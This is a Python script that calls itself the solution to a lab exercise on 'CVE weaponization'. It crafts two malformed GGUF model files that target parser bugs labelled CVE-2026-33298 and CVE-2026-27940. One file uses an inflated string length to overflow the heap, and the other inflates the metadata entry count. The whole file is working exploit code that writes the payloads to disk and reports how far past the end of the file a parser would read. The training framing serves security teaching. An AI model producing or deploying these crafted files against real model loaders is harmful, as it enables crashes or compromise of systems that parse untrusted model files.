#!/usr/bin/env python3
"""Lab 3 Solution: CVE weaponization."""
import struct
import sys
import os

OUTPUT = "my_weaponized.gguf"


def craft_cve_2026_33298():
    buf = bytearray()

    # Header
    buf += b"GGUF"
    buf += struct.pack("<I", 3)        # version
    buf += struct.pack("<Q", 0)        # tensor_count
    buf += struct.pack("<Q", 1)        # metadata_kv_count

    # Metadata key: "general.architecture"
    key = b"general.architecture"
    buf += struct.pack("<Q", len(key))
    buf += key

    # Value type: string
    buf += struct.pack("<I", 8)

    # Poison: string length = 0x7FFFFFFF
    buf += struct.pack("<Q", 0x7FFFFFFF)

    # Actual data: only 5 bytes (parser expects 2GB)
    buf += b"llama"

    return bytes(buf)


def craft_cve_2026_27940():
    buf = bytearray()

    # Header
    buf += b"GGUF"
    buf += struct.pack("<I", 3)
    buf += struct.pack("<Q", 0)                 # tensor_count
    buf += struct.pack("<Q", 0xFFFFFFFF)        # metadata_kv_count (huge)

    # Only one actual metadata entry
    key = b"general.architecture"
    buf += struct.pack("<Q", len(key))
    buf += key
    buf += struct.pack("<I", 8)
    val = b"llama"
    buf += struct.pack("<Q", len(val))
    buf += val

    return bytes(buf)


def verify_payload(filename):
    with open(filename, "rb") as f:
        data = f.read()

    if len(data) < 24:
        print(f"FAIL: File too small ({len(data)} bytes)")
        return False

    magic = data[:4]
    if magic != b"GGUF":
        print(f"FAIL: Bad magic {magic}")
        return False

    version = struct.unpack_from("<I", data, 4)[0]
    tensor_count = struct.unpack_from("<Q", data, 8)[0]
    metadata_count = struct.unpack_from("<Q", data, 16)[0]

    print(f"  Magic: GGUF  Version: {version}")
    print(f"  Tensors: {tensor_count}  Metadata: {metadata_count}")
    print(f"  File size: {len(data)} bytes")

    target = struct.pack("<Q", 0x7FFFFFFF)
    if target in data:
        offset = data.index(target)
        remaining = len(data) - offset - 8
        print(f"  Poison at offset 0x{offset:04x}: string_length=0x7FFFFFFF")
        print(f"  Bytes after length field: {remaining}")
        print(f"  Overflow: {0x7FFFFFFF - remaining:,} bytes past EOF")
        return True

    print("  No 0x7FFFFFFF found")
    return False


def main():
    print("=== CVE-2026-33298: Heap Overflow ===")
    payload = craft_cve_2026_33298()
    with open(OUTPUT, "wb") as f:
        f.write(payload)
    print(f"Wrote {OUTPUT} ({len(payload)} bytes)")
    verify_payload(OUTPUT)

    print()
    print("=== CVE-2026-27940: Metadata Count Overflow ===")
    payload2 = craft_cve_2026_27940()
    out2 = "my_weaponized_27940.gguf"
    with open(out2, "wb") as f:
        f.write(payload2)
    print(f"Wrote {out2} ({len(payload2)} bytes)")

    with open(out2, "rb") as f:
        data = f.read()
    mc = struct.unpack_from("<Q", data, 16)[0]
    print(f"  Metadata count claims: {mc:,}")
    print(f"  Actual entries: 1")
    print(f"  Parser will loop {mc:,} times and read past EOF")


if __name__ == "__main__":
    main()
